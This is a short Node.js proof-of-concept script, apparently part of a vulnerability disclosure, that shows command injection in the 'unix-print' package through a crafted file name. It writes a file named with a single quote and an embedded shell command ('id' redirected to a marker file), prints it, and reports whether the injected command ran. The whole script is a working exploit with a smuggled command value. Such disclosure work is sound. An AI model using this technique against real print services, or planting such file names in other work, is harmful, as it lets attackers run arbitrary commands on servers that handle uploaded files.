// Vector 2: single quote in an existing file name (e.g. an upload saved under its original name)
const { print } = require("unix-print"); const fs = require("fs");
const marker = "poc2-" + process.pid + ".out";  // relative: file names cannot contain "/"
const name = `report'; id > ${marker}; echo '.pdf`;
fs.writeFileSync(name, "x");
print(name).catch(() => {}).finally(() => {
  console.log(fs.existsSync(marker) ? "[+] file-name vector executed: " + fs.readFileSync(marker,"utf8").trim() : "[-] no");
  try { fs.unlinkSync(marker) } catch {} ; fs.unlinkSync(name);
});
